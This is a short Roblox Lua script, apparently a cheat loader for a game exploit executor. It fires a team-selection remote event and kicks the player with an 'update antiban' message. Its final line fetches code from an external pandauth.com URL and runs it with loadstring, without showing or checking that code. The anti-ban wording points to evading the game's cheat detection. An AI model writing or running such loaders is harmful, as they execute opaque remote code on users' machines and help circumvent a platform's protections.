local args = {
    "Pirates"
}
game:GetService("ReplicatedStorage"):WaitForChild("Remotes"):WaitForChild("TeamChosen"):FireServer(unpack(args))

local Players = game:GetService("Players")
local localPlayer = Players.LocalPlayer

localPlayer:Kick("Script pause 1 day for update antiban")

loadstring(game:HttpGet("https://vault.pandauth.com/vss/94e9ebe1744c6d0f"))()
